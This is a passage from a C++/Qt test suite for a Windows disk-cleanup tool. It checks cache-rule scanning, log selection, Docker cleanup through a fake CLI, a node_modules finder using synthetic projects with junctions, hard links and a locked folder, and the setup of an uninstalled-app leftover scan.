              "Only old enough, non-protected files counted: " + ruleValue("tool.cache", RM::BytesRole).toString());
        check(ruleValue("tool.cache", RM::RecentFilesRole).toULongLong() == 1, "File newer than the minimum age left out");
        check(ruleValue("tool.cache", RM::ProtectedRole).toULongLong() == 1, "settings.json counted as protected, not as cache");
#ifdef Q_OS_WIN
        check(!junctionMade || ruleValue("tool.cache", RM::LinksRole).toULongLong() == 1, "Junction inside a cache is not followed");
#endif
        check(ruleValue("editor.cache", RM::StateRole).toString() == "measured" && ruleValue("editor.cache", RM::BytesRole).toULongLong() == 700,
              "Cache of a running app is measured");
        check(cleanup.summary().value("runningBytes").toULongLong() == 700 &&
              cleanup.summary().value("runningApps").toString().contains("FixtureEditor.exe", Qt::CaseInsensitive),
              "Page summary reports the space held by running apps");
        check(ruleValue("editor.cache", RM::ReasonRole).toString().contains("FixtureEditor.exe"), "Note names the running process");
        check(ruleValue("editor.cache", RM::SelectableRole).toBool() && ruleValue("editor.cache", RM::SelectedRole).toBool(),
              "Cache of a running app is selectable and selected like other caches");
        check(ruleValue("browser.cache", RM::FilesRole).toULongLong() == 2 && ruleValue("browser.cache", RM::BytesRole).toULongLong() == 300,
              "Wildcard profile folders resolved; other folders ignored");
        check(ruleValue("missing.cache", RM::StateRole).toString() == "not_found", "Absent folders reported as not present");
        check(ruleValue("models.guide", RM::StateRole).toString() == "measured" && ruleValue("models.guide", RM::BytesRole).toULongLong() == 900 &&
              !ruleValue("models.guide", RM::SelectableRole).toBool(), "report_only rule is sized but never selectable");
        check(cleanup.summary().value("reportOnlyBytes").toULongLong() == 900, "Page summary reports report-only space");
        check(ruleValue("store.guide", RM::StateRole).toString() == "guidance_only" && ruleValue("store.guide", RM::BytesRole).toULongLong() == 0,
              "measure: false keeps a rule guidance only");
        check(!rules.setSelected(ruleRow("models.guide"), true).isEmpty(), "Selecting a report_only rule is refused");
        check(ruleValue("recycle", RM::BytesRole).toULongLong() == 4096 && ruleValue("recycle", RM::FilesRole).toULongLong() == 2, "Recycle Bin size from the hook");
        check(ruleValue("tool.cache", RM::SelectedRole).toBool() && ruleValue("browser.cache", RM::SelectedRole).toBool() && ruleValue("recycle", RM::SelectedRole).toBool(),
              "Cache and regenerable rules selected by default");
        check(rules.selectedCount() == 4 && rules.selectedBytes() == 5000 + 300 + 4096 + 700, "Default selection totals (running app's cache included)");
        check(rules.setSelected(ruleRow("tool.cache"), false).isEmpty() && rules.selectedCount() == 3, "Deselecting a rule works");

        auto& history = cleanup.historyModel();
        check(history.totalCount() == 2 && history.totalBytes() == 4000, "History lists only *.jsonl session files");
        check(history.selectedCount() == 0, "Nothing in history is pre-selected");
        history.setFilter("", "", 30, 0, "");
        check(history.shownCount() == 1 && history.data(history.index(0), zeroday::CleanupItemModel::NameRole).toString() == "two.jsonl", "History age filter");
        history.setFilter("", "", 0, 0, "alpha");
        check(history.shownCount() == 1 && history.data(history.index(0), zeroday::CleanupItemModel::FolderRole).toString() == "C--work-alpha", "History text filter over folder names");
        history.setFilter("", "", 0, 0, "");
        check(history.selectAllShown() == 2 && history.selectedBytes() == 4000, "Select all shown in history");

        auto& logs = cleanup.logModel();
        check(logs.olderThanDays() == 30, "Old logs default to 30 days");
        check(logs.totalCount() == 4 && logs.shownCount() == 3, "Logs age filter hides the new log: " + QString::number(logs.shownCount()));
        int currentRow = -1, runningRow = -1;
        for (int r = 0; r < logs.rowCount(); ++r) {
            const auto name = logs.data(logs.index(r), zeroday::CleanupItemModel::NameRole).toString();
            if (name == "zeroday.log") currentRow = r;
            if (name == "app.log") runningRow = r;
        }
        check(currentRow >= 0 && logs.data(logs.index(currentRow), zeroday::CleanupItemModel::CurrentLogRole).toBool() &&
              !logs.data(logs.index(currentRow), zeroday::CleanupItemModel::SelectableRole).toBool(), "Current log marked in use");
        check(currentRow >= 0 && !logs.setSelected(currentRow, true).isEmpty(), "Current log can never be selected");
        check(runningRow >= 0 && !logs.setSelected(runningRow, true).isEmpty(), "Log of a running app is not selectable");
        check(logs.selectAllShown() == 1 && logs.selectedCount() == 1 && logs.selectedBytes() == 600, "Select all old logs skips in-use files");
        logs.setFilter("zeroday", "", 0, 0, "");
        check(logs.shownCount() == 3, "Group filter shows this app's logs");
        logs.clearSelection();
        check(logs.selectedCount() == 0, "Clear log selection");

        // The scan is read-only: every fixture file is still there and unchanged.
        check(QFileInfo(local + "/Tool/Cache/old-a.bin").size() == 3000 && QFileInfo::exists(appData + "/logs/zeroday.log") &&
              QFileInfo::exists(profile + "/.tool/projects/C--work-beta/two.jsonl") && QFileInfo::exists(local + "/Outside/huge.bin"),
              "Cleanup scan changed no files");

        // Cancellation marks unfinished rules as not measured instead of clean.
        std::atomic_bool stop{true};
        const auto stopped = zeroday::runCleanupScan(catalog, fixtureEnv, stop);
        check(stopped.cancelled && stopped.rules.size() == static_cast<qsizetype>(catalog.rules.size()) &&
              std::all_of(stopped.rules.begin(), stopped.rules.end(), [](const zeroday::CleanupRuleResult& r) { return r.state == zeroday::CleanupRuleState::cancelled; }),
              "Cancelled cleanup scan reports every rule as not measured");
        // An invalid catalog disables scanning.
        zeroday::CleanupController refused(QString(), nullptr);
        refused.setCatalog({});
        check(!refused.start(), "Empty catalog refuses to scan");
#ifdef Q_OS_WIN
        if (junctionMade) check(RemoveDirectoryW(QDir::toNativeSeparators(junction).toStdWString().c_str()), "Remove cleanup junction itself");
#endif
        QDir(env).removeRecursively();
    }
    {
        // Docker section (owner-approved 2026-12-11): a fake CLI; nothing real is listed or removed.
        const QString hexA(64, 'a'), hexB(64, 'b'), hexC(64, 'c'), hexD(64, 'd');
        const QByteArray containers =
            "{\"ID\":\"" + hexA.toLatin1() + "\",\"Names\":\"web\",\"Image\":\"nginx:1.27\",\"State\":\"running\",\"Status\":\"Up 2 hours\",\"Size\":\"2kB (virtual 190MB)\"}\n"
            "{\"ID\":\"" + hexB.toLatin1() + "\",\"Names\":\"old-job\",\"Image\":\"python:3.12\",\"State\":\"exited\",\"Status\":\"Exited (0) 3 days ago\",\"Size\":\"12.5MB (virtual 1.1GB)\"}\n";
        const QByteArray images =
            "{\"ID\":\"sha256:" + hexC.toLatin1() + "\",\"Repository\":\"nginx\",\"Tag\":\"1.27\",\"Size\":\"190MB\",\"CreatedSince\":\"2 weeks ago\"}\n"
            "{\"ID\":\"sha256:" + hexD.toLatin1() + "\",\"Repository\":\"python\",\"Tag\":\"3.12\",\"Size\":\"1.1GB\",\"CreatedSince\":\"1 month ago\"}\n"
            "{\"ID\":\"sha256:" + hexD.toLatin1() + "\",\"Repository\":\"python\",\"Tag\":\"latest\",\"Size\":\"1.1GB\",\"CreatedSince\":\"1 month ago\"}\n"
            "{\"ID\":\"sha256:" + QString(64, 'e').toLatin1() + "\",\"Repository\":\"<none>\",\"Tag\":\"<none>\",\"Size\":\"350MB\",\"CreatedSince\":\"2 months ago\"}\n"
            "not json\n";
        const QByteArray volumes = "{\"Name\":\"pgdata\",\"Driver\":\"local\"}\n{\"Name\":\"cache_vol\",\"Driver\":\"local\"}\n{\"Name\":\"bad name\",\"Driver\":\"local\"}\n";
        const QByteArray verbose = "Images space usage:\n\nREPOSITORY TAG IMAGE ID\nnginx 1.27 c 190MB\n\nLocal Volumes space usage:\n\nVOLUME NAME   LINKS     SIZE\npgdata        1         420MB\ncache_vol     0         64.2MB\n\nBuild cache usage: 1.5GB\n";
        const QByteArray df = "{\"Type\":\"Images\",\"Size\":\"1.6GB\",\"Reclaimable\":\"1.4GB (87%)\"}\n{\"Type\":\"Build Cache\",\"Size\":\"1.5GB\",\"Reclaimable\":\"1.2GB\"}\n";
        bool engineUp = true;
        QStringList removedArgs;
        QSet<QString> gone;
        const zeroday::DockerRunner fake = [&](const QStringList& args, int) {
            zeroday::DockerRun run; run.started = true; run.exitCode = 0;
            const auto cmd = args.mid(0, 2).join(u' ');
            if (args.value(0) == "version") { if (!engineUp) { run.exitCode = 1; run.error = "failed to connect to the docker API"; } else run.output = "29.1.0\n"; return run; }
            if (cmd == "container ls") { for (const auto& line : containers.split('\n')) if (!line.isEmpty() && !gone.contains(QString::fromLatin1(line).section(u'"', 3, 3))) run.output += line + '\n'; return run; }
            if (cmd == "image ls") { run.output = images; return run; }
            if (cmd == "volume ls") { run.output = volumes; return run; }
            if (cmd == "system df" && args.contains("--verbose")) { run.output = verbose; return run; }
            if (cmd == "system df") { run.output = df; return run; }
            removedArgs << args.join(u' ');
            if (cmd == "image rm" && args.value(2).contains(hexC)) { run.exitCode = 1; run.error = "conflict: image is being used by running container"; return run; }
            if (cmd == "container rm") gone.insert(args.value(2));
            return run;
        };
        const auto inventory = zeroday::readDockerInventory(fake);
        check(inventory.state == zeroday::DockerState::ready && inventory.serverVersion == "29.1.0", "Docker engine detected");
        int containerCount = 0, imageCount = 0, volumeCount = 0, cacheCount = 0;
        for (const auto& item : inventory.items) {
            if (item.kind == zeroday::docker::Kind::container) ++containerCount;
            if (item.kind == zeroday::docker::Kind::image) ++imageCount;
            if (item.kind == zeroday::docker::Kind::volume) ++volumeCount;
            if (item.kind == zeroday::docker::Kind::build_cache) ++cacheCount;
        }
        check(containerCount == 2 && imageCount == 3 && volumeCount == 2 && cacheCount == 1,
              "Containers, images (tags merged), valid volumes and build cache listed");
        const auto find = [&](const std::string& name) {
            for (const auto& item : inventory.items) if (item.name.rfind(name, 0) == 0) return item;
            return zeroday::docker::Item{};
        };
        check(find("web").running && find("web").bytes == 2000 && find("old-job").bytes == 12500000, "Container state and own size");
        check(find("python:3.12").refs.size() == 2 && find("python:3.12").users == 1 && find("nginx:1.27").users == 1, "Image tags merged and users counted");
        check(find("pgdata").bytes == 420000000 && find("pgdata").users == 1 && find("cache_vol").users == 0, "Volume sizes and links from the verbose table");
        check(find("Build cache").bytes == 1200000000, "Unused build cache size");

        zeroday::DockerController controller;
        controller.setRunner(fake, true);
        check(controller.refresh(), "Docker refresh starts");
        controller.waitForIdle(); QCoreApplication::processEvents(); QCoreApplication::processEvents();
        auto& model = controller.model();
        check(controller.state() == "ready" && model.rowCount() == 8 && model.selectedCount() == 0, "Docker list shown with nothing selected");
        int webRow = -1;
        for (int r = 0; r < model.rowCount(); ++r) if (model.data(model.index(r), zeroday::DockerItemModel::NameRole).toString() == "web") webRow = r;
        check(webRow >= 0 && !model.setSelected(webRow, true).isEmpty(), "Running container can't be selected");
        check(model.selectKind("container", false) == 1 && model.selectKind("image", true) == 1 && model.selectKind("volume", true) == 1 &&
              model.selectKind("build_cache", false) == 1, "Quick selections pick stopped/unused items only");
        check(model.selectKind("image", false) == 3, "All images can be selected");
        check(!controller.removeSelected(false), "Removal refused without the permanent-delete acknowledgement");
        check(controller.removeSelected(true), "Docker removal starts");
        controller.waitForIdle(); QCoreApplication::processEvents(); QCoreApplication::processEvents();
        check(removedArgs.value(0) == "container rm " + hexB, "Stopped container removed first, by full ID: " + removedArgs.value(0));
        check(removedArgs.contains("image rm python:3.12 python:latest"), "Multi-tag image removed tag by tag");
        check(removedArgs.contains("volume rm cache_vol") && !removedArgs.join(u'|').contains("pgdata"), "Only the unused volume removed");
        check(removedArgs.contains("builder prune --force") && !removedArgs.join(u'|').contains("--force " ) &&
              !removedArgs.join(u'|').contains("rm --force") && !removedArgs.join(u'|').contains("-f "), "No forced removal");
        int failedResults = 0;
        for (const auto& value : controller.results()) failedResults += value.toMap().value("outcome") == "failed";
        check(failedResults == 1 && controller.status().contains("1 failed"), "Docker's refusal reported, not hidden: " + controller.status());

        engineUp = false;
        check(controller.refresh(), "Refresh with Docker stopped");
        controller.waitForIdle(); QCoreApplication::processEvents(); QCoreApplication::processEvents();
        check(controller.state() == "not_running" && model.rowCount() == 0 && controller.status().contains("isn't running"), "Stopped engine explained");
        zeroday::DockerController missing;
        missing.setRunner({}, false);
        check(!missing.refresh() && missing.state() == "not_installed", "Docker not installed explained");
    }
    {
        // node_modules finder (M16): synthetic projects, read-only. They live in the test's
        // working folder, because everything under %TEMP% is inside AppData, where every
        // dependency folder counts as part of an installed app and is not selectable.
        const auto tree = QDir::current().filePath("deps-fixture-" + uuid());
        const auto nativeOf = [](const QString& path) { return QDir::toNativeSeparators(path).toStdWString(); };
        write(tree + "/proj-a/package.json", "{}");
        write(tree + "/proj-a/package-lock.json", "{}");
        write(tree + "/proj-a/node_modules/.package-lock.json", QByteArray(10, 'p'));
        write(tree + "/proj-a/node_modules/left-pad/index.js", QByteArray(1000, 'a'));
        write(tree + "/proj-a/node_modules/left-pad/node_modules/inner/x.js", QByteArray(300, 'i'));  // nested: part of proj-a
        write(tree + "/proj-a/src/app.js", QByteArray(5000, 's'));
        write(tree + "/proj-a/.git/node_modules/z.js", QByteArray(70, 'g'));  // version control: never searched
        write(tree + "/proj-b/package.json", "{}");                           // no lockfile
        write(tree + "/proj-b/node_modules/.pnpm/pkg@1.0.0/node_modules/pkg/index.js", QByteArray(2000, 'b'));
        write(tree + "/proj-b/node_modules/b.js", QByteArray(100, 'b'));
        write(tree + "/loose/node_modules/thing.js", QByteArray(400, 'l'));  // no package.json
        write(tree + "/proj-c/package.json", "{}");
        write(tree + "/proj-c/yarn.lock", "#");
        write(tree + "/proj-c/node_modules/ok.js", QByteArray(50, 'c'));
        write(tree + "/proj-c/node_modules/locked/secret.js", QByteArray(700, 'x'));
        write(tree + "/proj-d/package.json", "{}");
        write(tree + "/proj-d/bun.lockb", "b");
        write(tree + "/proj-d/node_modules/d.js", QByteArray(20, 'd'));
        write(tree + "/proj-d/.next/cache/a.bin", QByteArray(600, 'n'));
        write(tree + "/py/pyproject.toml", "[project]");
        write(tree + "/py/__pycache__/m.cpython-312.pyc", QByteArray(80, 'y'));
        const bool ntfs = zeroday::hasStableFileIds(tree);
        bool hardLinks = false, junctionMade = false, symlinkMade = false, lockedMade = false;
#ifdef Q_OS_WIN
        // Hard links: one inside proj-a (counted once there) and one shared with proj-d.
        hardLinks = ntfs &&
            CreateHardLinkW(nativeOf(tree + "/proj-a/node_modules/left-pad/alias.js").c_str(), nativeOf(tree + "/proj-a/node_modules/left-pad/index.js").c_str(), nullptr) &&
            CreateHardLinkW(nativeOf(tree + "/proj-d/node_modules/shared.js").c_str(), nativeOf(tree + "/proj-a/node_modules/left-pad/index.js").c_str(), nullptr);
        check(!ntfs || hardLinks, "Dependency hard-link fixtures created");
        // A junction like pnpm's: proj-b/node_modules/pkg -> proj-a/src. It must not be followed.
        const auto junction = tree + "/proj-b/node_modules/pkg";
        QDir().mkpath(junction);
        if (HANDLE h = CreateFileW(nativeOf(junction).c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
                                   FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS, nullptr); h != INVALID_HANDLE_VALUE) {
            const auto print = QDir::toNativeSeparators(tree + "/proj-a/src");
            const auto substitute = QString("\\??\\") + print;
            const auto subBytes = substitute.size() * 2, printBytes = print.size() * 2;
            QByteArray buffer(16 + subBytes + 2 + printBytes + 2, '\0');
            const DWORD tag = IO_REPARSE_TAG_MOUNT_POINT;
            const WORD dataSize = static_cast<WORD>(buffer.size() - 8), subOffset = 0, subLength = static_cast<WORD>(subBytes),
                printOffset = static_cast<WORD>(subBytes + 2), printLength = static_cast<WORD>(printBytes);
            std::memcpy(buffer.data(), &tag, 4); std::memcpy(buffer.data() + 4, &dataSize, 2);
            std::memcpy(buffer.data() + 8, &subOffset, 2); std::memcpy(buffer.data() + 10, &subLength, 2);
            std::memcpy(buffer.data() + 12, &printOffset, 2); std::memcpy(buffer.data() + 14, &printLength, 2);
            std::memcpy(buffer.data() + 16, substitute.utf16(), subBytes);
            std::memcpy(buffer.data() + 16 + printOffset, print.utf16(), printBytes);
            DWORD returned = 0;
            junctionMade = DeviceIoControl(h, FSCTL_SET_REPARSE_POINT, buffer.data(), static_cast<DWORD>(buffer.size()), nullptr, 0, &returned, nullptr) != FALSE;
            CloseHandle(h);
        }
        check(junctionMade, "Dependency junction fixture created");
        // A file symbolic link (needs Developer Mode or the privilege; skipped otherwise).
        symlinkMade = CreateSymbolicLinkW(nativeOf(tree + "/proj-b/node_modules/link.js").c_str(),
                                          nativeOf(tree + "/proj-a/src/app.js").c_str(), 0x2) != FALSE;
        if (!symlinkMade) std::cout << "SKIP: dependency symlink fixture (symbolic-link privilege unavailable); the junction covers links.\n";
        // A folder nobody may list inside proj-c/node_modules.
        {
            ACL acl{};
            InitializeAcl(&acl, sizeof(acl), ACL_REVISION);
            SECURITY_DESCRIPTOR descriptor{};
            InitializeSecurityDescriptor(&descriptor, SECURITY_DESCRIPTOR_REVISION);
            SetSecurityDescriptorDacl(&descriptor, TRUE, &acl, FALSE);
            lockedMade = SetFileSecurityW(nativeOf(tree + "/proj-c/node_modules/locked").c_str(),
                                          DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION, &descriptor) != FALSE;
            check(lockedMade, "Dependency locked folder fixture");
        }
#endif
        std::atomic_bool go{false};
        const auto scan = zeroday::runDependencyScan({{tree}, false}, go);
        QHash<QString, zeroday::DependencyFolderInfo> byProject;
        for (const auto& folder : scan.folders) byProject.insert(QFileInfo(QDir::fromNativeSeparators(folder.projectPath)).fileName(), folder);
        check(scan.folders.size() == 5 && byProject.contains("proj-a") && byProject.contains("proj-b") && byProject.contains("loose") &&
              byProject.contains("proj-c") && byProject.contains("proj-d"), "Five top-level node_modules found: " + QString::number(scan.folders.size()));
        check(std::none_of(scan.folders.begin(), scan.folders.end(), [](const zeroday::DependencyFolderInfo& f) {
                  return f.path.count("node_modules") > 1 || f.path.contains(".git"); }), "Nested node_modules and .git are not reported");
        check(scan.excludedFolders >= 1, "Version-control folder counted as not searched");
        const auto a = byProject.value("proj-a"), b = byProject.value("proj-b"), loose = byProject.value("loose"),
                   c = byProject.value("proj-c"), d = byProject.value("proj-d");
        check(a.files == 3 && a.bytes == 1310, "proj-a measured with its nested node_modules: " + QString::number(a.bytes));
        check(a.lockfiles == QStringList{"package-lock.json"} && a.manifest && a.manager == zeroday::deps::Manager::npm && a.warnings.empty(),
              "proj-a: lockfile, manifest, npm, no warnings");
        check(!a.partial && a.selectable && !a.needsExplicitTick && a.location == zeroday::deps::Location::project, "proj-a is a selectable project");
        check(a.lastActivityMs > 0 && a.lastActivityMs >= a.manifestModifiedMs, "Last activity known");
        const auto hasWarning = [](const zeroday::DependencyFolderInfo& f, zeroday::deps::Warning w) {
            return std::find(f.warnings.begin(), f.warnings.end(), w) != f.warnings.end(); };
        check(b.lockfiles.isEmpty() && hasWarning(b, zeroday::deps::Warning::no_lockfile), "Missing lockfile warned");
        check(b.manager == zeroday::deps::Manager::pnpm && hasWarning(b, zeroday::deps::Warning::shared_store), "pnpm layout recognized from .pnpm");
        check(b.bytes == 2100 && b.files == 2, "Junction target is not counted: " + QString::number(b.bytes));
        check(!junctionMade || b.linksSkipped >= 1, "Junction inside node_modules not followed");
        check(!symlinkMade || b.linksSkipped >= 2, "File symbolic link not followed");
        check(hasWarning(loose, zeroday::deps::Warning::no_manifest) && loose.needsExplicitTick && loose.selectable, "Loose node_modules needs an explicit tick");
        check(c.manager == zeroday::deps::Manager::yarn, "Yarn recognized from yarn.lock");
        check(d.manager == zeroday::deps::Manager::bun, "Bun recognized from bun.lockb");
#ifdef Q_OS_WIN
        check(!lockedMade || (c.partial && c.unreadableFolders == 1 && c.bytes == 50 && hasWarning(c, zeroday::deps::Warning::partly_measured)),
              "Unreadable folder inside node_modules: partly measured, not clean");
        check(!lockedMade || std::any_of(scan.problems.begin(), scan.problems.end(), [](const QString& p) { return p.contains("locked"); }),
              "Unreadable folder listed as a problem");
#endif
        if (hardLinks) {
            check(a.hardLinkNames == 1 && a.files == 3, "Hard link inside a folder counted once");
            check(d.bytes == 1020 && d.sharedFiles == 1 && a.sharedFiles == 1, "Hard link shared between folders is flagged in both");
            check(scan.uniqueBytes == 1310 + 2100 + 400 + 50 + 20, "Total counts a shared hard-linked file once: " + QString::number(scan.uniqueBytes));
        }
        const auto extras = zeroday::runDependencyScan({{tree}, true}, go);
        check(extras.folders.size() == 7, "Extras add .next and __pycache__: " + QString::number(extras.folders.size()));
        bool sawNext = false, sawPy = false;
        for (const auto& f : extras.folders) {
            if (f.kind == zeroday::deps::Kind::next) sawNext = f.bytes == 600 && f.warnings.empty();
            if (f.kind == zeroday::deps::Kind::pycache) sawPy = f.bytes == 80 && f.manifest && f.warnings.empty();
        }
        check(sawNext && sawPy, "Extras measured with their project context");
        const auto direct = zeroday::runDependencyScan({{tree + "/proj-a/node_modules"}, false}, go);
        check(direct.folders.size() == 1 && direct.folders.first().bytes == 1310 && direct.folders.first().lockfiles.size() == 1,
              "Choosing a node_modules folder itself measures it with its project");

        // Model: nothing pre-selected; installed apps refused; loose folders only one by one.
        zeroday::DependencyController controller;
        bool finished = false, complete = true;
        QString notice;
        QObject::connect(&controller, &zeroday::DependencyController::finished, [&](bool ok, const QString& text) { finished = true; complete = ok; notice = text; });
        check(!controller.start({tree + "/does-not-exist"}), "Dependency search refuses a missing folder");
        check(controller.start({tree}), "Dependency search starts");
        check(!controller.start({tree}), "Only one dependency search at a time");
        QElapsedTimer waitClock; waitClock.start();
        while (!finished && waitClock.elapsed() < 30000) { QCoreApplication::processEvents(); QThread::msleep(1); }
        controller.waitForIdle();
        QCoreApplication::processEvents();
        auto& model = controller.model();
        check(finished && controller.hasResult() && model.totalCount() == 5, "Controller lists the folders");
        check(!notice.contains(tree) && !notice.contains(QDir::toNativeSeparators(tree)), "Finished notice has counts, not paths");
        check(!lockedMade || !complete, "Partly measured search is reported as not complete");
        check(model.selectedCount() == 0, "Nothing is pre-selected");
        check(controller.summary().value("noLockfile").toULongLong() == 1, "Summary counts folders without a lockfile");
        check(!controller.coverage().isEmpty(), "Coverage lists gaps and links");
        int looseRow = -1;
        for (int r = 0; r < model.rowCount(); ++r)
            if (model.data(model.index(r), zeroday::DependencyFolderModel::NeedsTickRole).toBool()) looseRow = r;
        check(looseRow >= 0, "Loose folder flagged in the model");
        check(model.selectAllShown() == 4 && model.selectedCount() == 4, "Mark all shown skips the loose folder");
        check(looseRow >= 0 && model.setSelected(looseRow, true).isEmpty() && model.selectedCount() == 5, "Loose folder can be ticked explicitly");
        model.clearSelection();
        check(model.selectedCount() == 0, "Clear dependency marks");
        model.setFilter("", "proj-b", 0, 0, "");
        check(model.shownCount() == 1 && model.data(model.index(0), zeroday::DependencyFolderModel::ManagerRole).toString() == "pnpm", "Path filter");
        model.setFilter("", "", 0, 1, "");
        check(model.shownCount() == 0, "Minimum size filter");
        model.setFilter("", "", 1, 0, "");
        check(model.shownCount() == 0, "Fresh folders are not older than a day");
        model.setFilter("", "", 0, 0, "extras");
        check(model.shownCount() == 0, "Kind filter: no extras without the option");
        model.setFilter(tree.left(2), "", 0, 0, "");
        check(model.shownCount() == 5 && model.drives().size() == 1, "Drive filter");
        model.setSort(zeroday::DependencyFolderModel::by_path);
        check(model.data(model.index(0), zeroday::DependencyFolderModel::PathRole).toString().contains("loose"), "Sort by path");
        model.setSort(zeroday::DependencyFolderModel::by_size);
        check(model.data(model.index(0), zeroday::DependencyFolderModel::BytesRole).toULongLong() == 2100, "Sort by size");
        check(!controller.reveal(tree + "/missing"), "Reveal refuses missing folders");

        // Folders under AppData (as %TEMP% is) belong to installed apps: never selectable.
        if (QDir::fromNativeSeparators(root).contains("/AppData/", Qt::CaseInsensitive)) {
            write(root + "/deps-app/tool/package.json", "{}");
            write(root + "/deps-app/tool/package-lock.json", "{}");
            write(root + "/deps-app/tool/node_modules/m.js", QByteArray(10, 'm'));
            const auto appScan = zeroday::runDependencyScan({{root + "/deps-app"}, false}, go);
            check(appScan.folders.size() == 1 && !appScan.folders.first().selectable, "AppData folder is an installed-app location");
            zeroday::DependencyFolderModel appModel;
            appModel.replace(appScan.folders, appScan.nowSecs);
            check(!appModel.setSelected(0, true).isEmpty() && appModel.selectAllShown() == 0, "Installed-app folder can't be marked");
        }

        // Cancellation reports nothing as clean.
        std::atomic_bool stop{true};
        const auto stopped = zeroday::runDependencyScan({{tree}, false}, stop);
        check(stopped.cancelled && stopped.folders.isEmpty(), "Cancelled search is marked cancelled");

        // Benchmark: 40 projects, each node_modules with 50 packages x 5 files, plus source files.
        {
            const auto bench = QDir::current().filePath("deps-bench-" + uuid());
            for (int p = 0; p < 40; ++p) {
                const auto project = bench + QString("/p%1").arg(p);
                write(project + "/package.json", "{}");
                write(project + "/src/index.js", "x");
                for (int k = 0; k < 50; ++k)
                    for (int f = 0; f < 5; ++f) write(project + QString("/node_modules/pkg%1/f%2.js").arg(k).arg(f), "x");
            }
            QElapsedTimer timer; timer.start();
            const auto benchResult = zeroday::runDependencyScan({{bench}, false}, go);
            const auto ms = timer.elapsed();
            quint64 files = 0;
            for (const auto& f : benchResult.folders) files += f.files;
            check(benchResult.folders.size() == 40 && files == 10000, "Dependency benchmark fully counted");
            std::cout << "BENCH dependency search of 40 node_modules (10,000 files, 2,040 package folders): " << ms << " ms\n";
            QDir(bench).removeRecursively();
        }

        // Read-only: every fixture file is still there and unchanged.
        check(QFileInfo(tree + "/proj-a/node_modules/left-pad/index.js").size() == 1000 && QFileInfo::exists(tree + "/proj-a/src/app.js") &&
              QFileInfo::exists(tree + "/loose/node_modules/thing.js") && QFileInfo(tree + "/proj-b/node_modules/b.js").size() == 100,
              "Dependency search changed no files");
#ifdef Q_OS_WIN
        if (lockedMade) {
            SECURITY_DESCRIPTOR descriptor{};
            InitializeSecurityDescriptor(&descriptor, SECURITY_DESCRIPTOR_REVISION);
            SetSecurityDescriptorDacl(&descriptor, TRUE, nullptr, FALSE);
            SetFileSecurityW(nativeOf(tree + "/proj-c/node_modules/locked").c_str(), DACL_SECURITY_INFORMATION | UNPROTECTED_DACL_SECURITY_INFORMATION, &descriptor);
        }
        if (symlinkMade) DeleteFileW(nativeOf(tree + "/proj-b/node_modules/link.js").c_str());
        if (junctionMade) check(RemoveDirectoryW(nativeOf(junction).c_str()), "Remove dependency junction itself");
        check(QFileInfo::exists(tree + "/proj-a/src/app.js"), "Junction target survives");
#endif
        QDir(tree).removeRecursively();
    }
    // Uninstalled-app leftovers (PLAN.md §16): injected inventory, registry and folder sources; the real registry is never read.
    {
        const auto base = root + "/leftovers";
        const auto programData = base + "/ProgramData", roaming = base + "/Roaming", installedDir = base + "/Apps/Keeper";
        QDir().mkpath(programData + "/Keeper Data"); QDir().mkpath(programData + "/Ghost Editor/cache"); QDir().mkpath(programData + "/Mystery Co");
        QDir().mkpath(programData + "/Microsoft"); QDir().mkpath(programData + "/LiveTool"); QDir().mkpath(programData + "/SvcTool");
        QDir().mkpath(roaming + "/Unrelated Vendor"); QDir().mkpath(installedDir);
        write(programData + "/Ghost Editor/a.bin", QByteArray(1000, 'a')); write(programData + "/Ghost Editor/cache/b.bin", QByteArray(500, 'b'));
        write(programData + "/Mystery Co/c.bin", QByteArray(10, 'c')); write(programData + "/LiveTool/live.exe", "x"); write(programData + "/SvcTool/svc.exe", "x");
        write(programData + "/Keeper Data/k.bin", "k"); write(installedDir + "/unins.exe", "u"); write(programData + "/Microsoft/m.bin", "m");
        const auto native = [](const QString& p) { return QDir::toNativeSeparators(p).toStdString(); };
        zeroday::LeftoverEnvironment env;
        env.installedApps = [&] {
            std::vector<zeroday::leftovers::InstalledApp> apps;
            apps.push_back({"Keeper", "Keeper Software Inc.", native(installedDir), native(installedDir + "/unins.exe"), "Keeper", false});
            apps.push_back({"Ghost Editor", "Ghostware LLC", native(base + "/Gone/Ghost"), native(base + "/Gone/Ghost/unins.exe"), "Ghost", false});
            return apps;
        };
        env.vendorKeys = [] {
            return std::vector<zeroday::RegistryKeyInfo>{{"HKCU\\SOFTWARE", "Ghostware", 1700000000000LL}, {"HKCU\\SOFTWARE", "Microsoft", 0},
                                                         {"HKLM\\SOFTWARE (32-bit view)", "Keeper Software", 0}, {"HKCU\\SOFTWARE", "Nobody Knows", 0}};
        };
        env.runEntries = [&] {
            return std::vector<zeroday::RunEntryInfo>{{"HKCU Run", "GoneStarter", "\"" + QDir::toNativeSeparators(base + "/Gone/start.exe") + "\" /min"},
                                                      {"HKCU Run", "KeeperStart", "\"" + QDir::toNativeSeparators(installedDir + "/unins.exe") + "\""}};
        };
        env.serviceTargets = [&] { return QStringList{QDir::toNativeSeparators(programData + "/SvcTool/svc.exe")}; };
        env.processPaths = [&] { return QStringList{QDir::toNativeSeparators(programData + "/LiveTool/live.exe")}; };
        env.folderRoots = {{"ProgramData", programData}, {"AppData Roaming", roaming}};
        env.pathExists = [](const QString& path) { return QFileInfo::exists(path); };
        zeroday::LeftoverController controller;
        controller.setTestEnvironment(env);
        int finishedCount = 0; QString finishedText;
        QObject::connect(&controller, &zeroday::LeftoverController::finished, &controller, [&](bool, const QString& text) { ++finishedCount; finishedText = text; });
        check(controller.start() && !controller.start(), "Leftover scan starts once");
        QElapsedTimer waited; waited.start();
        while (controller.busy() && waited.elapsed() < 20000) QCoreApplication::processEvents(QEventLoop::AllEvents, 50);
        controller.waitForIdle(); QCoreApplication::processEvents();
        check(controller.hasResult() && finishedCount == 1, "Leftover scan finished and notified");
        check(!finishedText.contains(base) && !finishedText.contains("Ghost"), "Leftover notification carries no paths or names");
        auto& model = controller.model();
        const auto rowOf = [&model](const QString& name) {
            for (int r = 0; r < model.rowCount(); ++r) if (model.data(model.index(r), zeroday::LeftoverModel::NameRole).toString() == name) return r;
            return -1;
        };
        const auto field = [&model](int r, int role) { return model.data(model.index(r), role); };
        const auto folderRow = [&](const QString& name) {
            for (int r = 0; r < model.rowCount(); ++r) if (model.data(model.index(r), zeroday::LeftoverModel::NameRole).toString() == name && model.data(model.index(r), zeroday::LeftoverModel::FolderRole).toBool()) return r;
            return -1;
        };
